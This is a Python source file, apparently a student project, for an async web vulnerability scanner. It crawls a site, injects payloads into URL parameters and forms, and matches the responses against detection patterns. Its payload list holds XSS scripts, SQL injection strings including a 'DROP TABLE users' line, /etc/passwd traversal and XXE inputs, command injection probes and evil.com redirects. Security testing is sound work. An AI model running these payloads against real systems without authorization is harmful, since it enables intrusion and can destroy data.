#!/usr/bin/env python3
"""
Project #25 — Web Vulnerability Scanner (XSS, SQLi)
Batch 3: Vulnerability Scanning & Analysis
Async crawler + injection tester for:
  XSS, SQLi, CSRF, Open Redirect, IDOR hints,
  Command Injection, Path Traversal, SSTI, XXE hints.
"""

import argparse
import asyncio
import json
import re
import sys
import time
import urllib.parse
from collections import defaultdict
from datetime import datetime
from html.parser import HTMLParser
from typing import Optional
from urllib.parse import urljoin, urlparse

try:
    import urllib.request
    import http.client
except ImportError:
    pass

C = {
    "cyan":   "\033[36m", "green":  "\033[32m", "yellow": "\033[33m",
    "red":    "\033[31m", "bold":   "\033[1m",  "reset":  "\033[0m",
    "dim":    "\033[90m",
}
def c(col, txt): return f"{C.get(col,'')}{txt}{C['reset']}"

SEV_COLOR = {"CRITICAL":"red","HIGH":"red","MEDIUM":"yellow","LOW":"dim"}
UA = "Mozilla/5.0 (compatible; WebVulnScanner/1.0)"

# ── Payloads ──────────────────────────────────────────────────────────────────

PAYLOADS = {
    "xss": [
        '<script>alert("XSS")</script>',
        '"><script>alert(1)</script>',
        "'><img src=x onerror=alert(1)>",
        '<svg onload=alert(1)>',
        'javascript:alert(1)',
        '"><iframe src=javascript:alert(1)>',
        "{{7*7}}",          # SSTI probe
    ],
    "sqli": [
        "'",
        "\"",
        "' OR '1'='1",
        "' OR 1=1--",
        "\" OR \"\"=\"",
        "' OR 'x'='x",
        "1 AND 1=1",
        "1 AND 1=2",
        "'; DROP TABLE users--",
        "1' ORDER BY 1--",
        "1 UNION SELECT NULL--",
        "' WAITFOR DELAY '0:0:3'--",  # time-based blind
        "' AND SLEEP(3)--",
    ],
    "path_traversal": [
        "../../../../etc/passwd",
        "..%2F..%2F..%2Fetc%2Fpasswd",
        "%2e%2e/%2e%2e/etc/passwd",
        "....//....//etc/passwd",
    ],
    "cmd_injection": [
        "; ls",
        "| id",
        "; whoami",
        "` id `",
        "$(id)",
        "& dir",
    ],
    "open_redirect": [
        "https://evil.com",
        "//evil.com",
        "/\\evil.com",
    ],
    "ssti": [
        "{{7*7}}",
        "${7*7}",
        "#{7*7}",
        "<%= 7*7 %>",
    ],
    "xxe": [
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    ],
}

# Detection signatures
DETECTION = {
    "xss": [
        re.compile(r'alert\("XSS"\)', re.I),
        re.compile(r'<script>alert\(1\)</script>', re.I),
        re.compile(r'onerror=alert\(1\)', re.I),
        re.compile(r'<svg\s+onload=alert\(1\)', re.I),
    ],
    "sqli": [
        re.compile(r"you have an error in your sql syntax", re.I),
        re.compile(r"warning.*mysql.*", re.I),
        re.compile(r"unclosed quotation mark", re.I),
        re.compile(r"quoted string not properly terminated", re.I),
        re.compile(r"pg_query\(\)", re.I),
        re.compile(r"syntax error.*postgresql", re.I),
        re.compile(r"ORA-\d{5}", re.I),
        re.compile(r"microsoft jet database engine", re.I),
        re.compile(r"odbc microsoft access driver", re.I),
    ],
    "path_traversal": [
        re.compile(r"root:.*:0:0:", re.I),
        re.compile(r"\[boot loader\]", re.I),
        re.compile(r"/bin/bash", re.I),
    ],
    "cmd_injection": [
        re.compile(r"uid=\d+\("),
        re.compile(r"root@", re.I),
        re.compile(r"Volume in drive"),
    ],
    "ssti": [
        re.compile(r"\b49\b"),   # 7*7=49 in template context
    ],
    "xxe": [
        re.compile(r"root:.*:0:0:"),
    ],
    "open_redirect": [
        re.compile(r"location:\s*https?://evil\.com", re.I),
        re.compile(r"location:\s*//evil\.com", re.I),
    ],
}


# ── HTML Parser (extract forms and links) ────────────────────────────────────

class PageParser(HTMLParser):
    def __init__(self, base_url: str):
        super().__init__()
        self.base_url = base_url
        self.links:  list[str]  = []
        self.forms:  list[dict] = []
        self._current_form: Optional[dict] = None

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        if tag == "a" and attrs.get("href"):
            url = urljoin(self.base_url, attrs["href"])
            if urlparse(url).netloc == urlparse(self.base_url).netloc:
                self.links.append(url)

        elif tag == "form":
            self._current_form = {
                "action": urljoin(self.base_url, attrs.get("action", "")),
                "method": attrs.get("method", "get").upper(),
                "inputs": [],
            }
            self.forms.append(self._current_form)

        elif tag == "input" and self._current_form is not None:
            itype = attrs.get("type","text").lower()
            if itype not in ("submit","button","image","hidden","file"):
                self._current_form["inputs"].append({
                    "name":  attrs.get("name",""),
                    "type":  itype,
                    "value": attrs.get("value",""),
                })

    def handle_endtag(self, tag):
        if tag == "form":
            self._current_form = None


# ── HTTP helpers ─────────────────────────────────────────────────────────────

def http_get(url: str, timeout: int = 10) -> Optional[tuple]:
    try:
        req = urllib.request.Request(
            url, headers={"User-Agent": UA, "Accept": "*/*"})
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            body    = resp.read(65536).decode("utf-8", errors="ignore")
            headers = dict(resp.headers)
            return body, headers, resp.status, resp.url
    except Exception as e:
        return None


def http_post(url: str, data: dict, timeout: int = 10) -> Optional[tuple]:
    try:
        payload  = urllib.parse.urlencode(data).encode()
        req      = urllib.request.Request(
            url, data=payload,
            headers={"User-Agent": UA,
                     "Content-Type": "application/x-www-form-urlencoded"})
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            body    = resp.read(65536).decode("utf-8", errors="ignore")
            headers = dict(resp.headers)
            return body, headers, resp.status, resp.url
    except Exception as e:
        return None


def inject_url_param(url: str, param: str, payload: str) -> str:
    parsed = urlparse(url)
    qs     = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    qs[param] = [payload]
    new_qs    = urllib.parse.urlencode(qs, doseq=True)
    return parsed._replace(query=new_qs).geturl()


# ── Vulnerability checks ──────────────────────────────────────────────────────

class Finding:
    def __init__(self, vuln_type: str, severity: str, url: str,
                 param: str, payload: str, evidence: str):
        self.vuln_type = vuln_type
        self.severity  = severity
        self.url       = url
        self.param     = param
        self.payload   = payload
        self.evidence  = evidence[:100]
        self.time      = datetime.now().isoformat()

    def to_dict(self) -> dict:
        return {k: v for k, v in self.__dict__.items()}

    def print(self):
        col = SEV_COLOR.get(self.severity, "dim")
        print(c(col, f"\n  [{self.severity}] {self.vuln_type}"))
        print(c("dim", f"    URL    : {self.url[:80]}"))
        print(c("dim", f"    Param  : {self.param}"))
        print(c("dim", f"    Payload: {self.payload[:60]}"))
        print(c("red", f"    Evidence: {self.evidence[:80]}"))


class WebVulnScanner:
    def __init__(self, target: str, depth: int, delay: float,
                 vuln_types: list[str], verbose: bool):
        self.target     = target.rstrip("/")
        self.depth      = depth
        self.delay      = delay
        self.vuln_types = vuln_types
        self.verbose    = verbose
        self.visited:   set = set()
        self.findings:  list[Finding] = []
        self.crawled    = 0

    def _detect(self, vuln_type: str, response_body: str,
                response_headers: dict, final_url: str) -> Optional[str]:
        for pat in DETECTION.get(vuln_type, []):
            m = pat.search(response_body)
            if m:
                return m.group(0)
        if vuln_type == "open_redirect":
            loc = response_headers.get("Location", "")
            if "evil.com" in loc:
                return loc
        return None

    def _test_url_params(self, url: str):
        parsed = urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        if not params:
            return
        for param in params:
            for vtype in self.vuln_types:
                for payload in PAYLOADS.get(vtype, [])[:5]:
                    injected = inject_url_param(url, param, payload)
                    result   = http_get(injected)
                    if result:
                        body, headers, _, final_url = result
                        evidence = self._detect(vtype, body, headers, final_url)
                        if evidence:
                            f = Finding(vtype.upper(), self._sev(vtype),
                                        url, param, payload, evidence)
                            self.findings.append(f)
                            f.print()
                    if self.delay:
                        time.sleep(self.delay)

    def _test_form(self, form: dict):
        if not form.get("inputs"):
            return
        for vtype in self.vuln_types:
            for payload in PAYLOADS.get(vtype, [])[:4]:
                data = {}
                for inp in form["inputs"]:
                    name = inp.get("name")
                    if name:
                        data[name] = payload
                if not data:
                    continue
                method = form.get("method","GET")
                action = form.get("action", self.target)
                result = (http_post(action, data) if method == "POST"
                          else http_get(action + "?" + urllib.parse.urlencode(data)))
                if result:
                    body, headers, _, final_url = result
                    evidence = self._detect(vtype, body, headers, final_url)
                    if evidence:
                        param = list(data.keys())[0]
                        f = Finding(vtype.upper(), self._sev(vtype),
                                    action, f"form:{param}", payload, evidence)
                        self.findings.append(f)
                        f.print()
                if self.delay:
                    time.sleep(self.delay)

    def _check_security_headers(self, url: str, headers: dict) -> list[Finding]:
        issues = []
        checks = {
            "Content-Security-Policy": ("Missing CSP header", "MEDIUM"),
            "X-Frame-Options":         ("Missing clickjack protection", "LOW"),
            "X-Content-Type-Options":  ("Missing MIME sniff protection", "LOW"),
            "Strict-Transport-Security":("Missing HSTS header", "MEDIUM"),
        }
        for header, (desc, sev) in checks.items():
            if header not in headers:
                f = Finding("MISSING_HEADER", sev, url, header, "", desc)
                issues.append(f)
        return issues

    def _sev(self, vtype: str) -> str:
        sev_map = {
            "sqli":           "CRITICAL",
            "cmd_injection":  "CRITICAL",
            "xxe":            "HIGH",
            "path_traversal": "HIGH",
            "ssti":           "HIGH",
            "xss":            "MEDIUM",
            "open_redirect":  "MEDIUM",
        }
        return sev_map.get(vtype, "MEDIUM")

    def crawl_and_test(self, url: str = None, depth: int = 0):
        url = url or self.target
        if url in self.visited or depth > self.depth:
            return
        self.visited.add(url)

        if self.verbose:
            print(c("dim", f"  [{depth}] {url[:70]}"))

        result = http_get(url)
        if not result:
            return
        body, headers, status, _ = result
        self.crawled += 1

        # Security headers on first page
        if depth == 0:
            header_issues = self._check_security_headers(url, headers)
            self.findings.extend(header_issues)
            for f in header_issues:
                if self.verbose:
                    print(c("yellow", f"  [HEADER] {f.param}: {f.evidence}"))

        # Test URL params
        self._test_url_params(url)

        # Parse and test forms
        parser = PageParser(url)
        try:
            parser.feed(body)
        except Exception:
            pass

        for form in parser.forms:
            self._test_form(form)

        # Crawl links
        if depth < self.depth:
            for link in parser.links[:15]:
                if link not in self.visited:
                    self.crawl_and_test(link, depth + 1)

    def scan(self) -> list[Finding]:
        print(c("cyan", f"\n[*] Starting scan: {self.target}"))
        print(c("dim", f"    Depth: {self.depth}  Delay: {self.delay}s  "
                f"Tests: {', '.join(self.vuln_types)}\n"))
        print(f"  Severity    Vuln Type          URL")
        print("  " + "─" * 70)

        self.crawl_and_test()
        return self.findings


def main():
    parser = argparse.ArgumentParser(
        description="Web Vulnerability Scanner — Batch 3 Project #25",
        epilog="""
Examples:
  python web_vuln_scanner.py http://testphp.vulnweb.com/
  python web_vuln_scanner.py http://localhost:8080 --depth 3
  python web_vuln_scanner.py http://target.com --types xss sqli
  python web_vuln_scanner.py http://target.com --verbose -o report.json
        """
    )
    parser.add_argument("target", help="Target URL")
    parser.add_argument("--depth",   type=int, default=2)
    parser.add_argument("--delay",   type=float, default=0.1)
    parser.add_argument("--types",   nargs="+",
                        choices=list(PAYLOADS.keys()),
                        default=["xss","sqli","path_traversal","open_redirect","ssti"])
    parser.add_argument("--verbose", action="store_true")
    parser.add_argument("-o","--output", help="Save report to JSON")
    args = parser.parse_args()

    if not args.target.startswith(("http://","https://")):
        args.target = "http://" + args.target

    print(c("cyan", """
╔══════════════════════════════════════╗
║   Web Vulnerability Scanner          ║
║  Batch 3 — Vulnerability Scanning    ║
╚══════════════════════════════════════╝"""))

    scanner  = WebVulnScanner(args.target, args.depth, args.delay,
                               args.types, args.verbose)
    start    = time.time()
    findings = scanner.scan()
    elapsed  = time.time() - start

    # Summary
    by_sev = defaultdict(list)
    for f in findings:
        by_sev[f.severity].append(f)

    print(c("bold", f"\n══ Scan Complete ═══════════════════════════════"))
    print(f"  Target    : {args.target}")
    print(f"  URLs crawled : {scanner.crawled}")
    print(f"  Duration  : {elapsed:.1f}s")
    print(f"  Findings  : {len(findings)}")
    for sev in ["CRITICAL","HIGH","MEDIUM","LOW"]:
        if by_sev[sev]:
            print(f"    {c(SEV_COLOR[sev],sev):<22} {len(by_sev[sev])}")

    if not findings:
        print(c("green", "  ✓ No vulnerabilities detected"))

    if args.output:
        with open(args.output, "w") as f:
            json.dump({
                "target":      args.target,
                "scan_time":   datetime.now().isoformat(),
                "duration_s":  round(elapsed,1),
                "findings":    [f.to_dict() for f in findings],
            }, f, indent=2)
        print(c("cyan", f"\n[*] Report saved to {args.output}"))


if __name__ == "__main__":
    main()
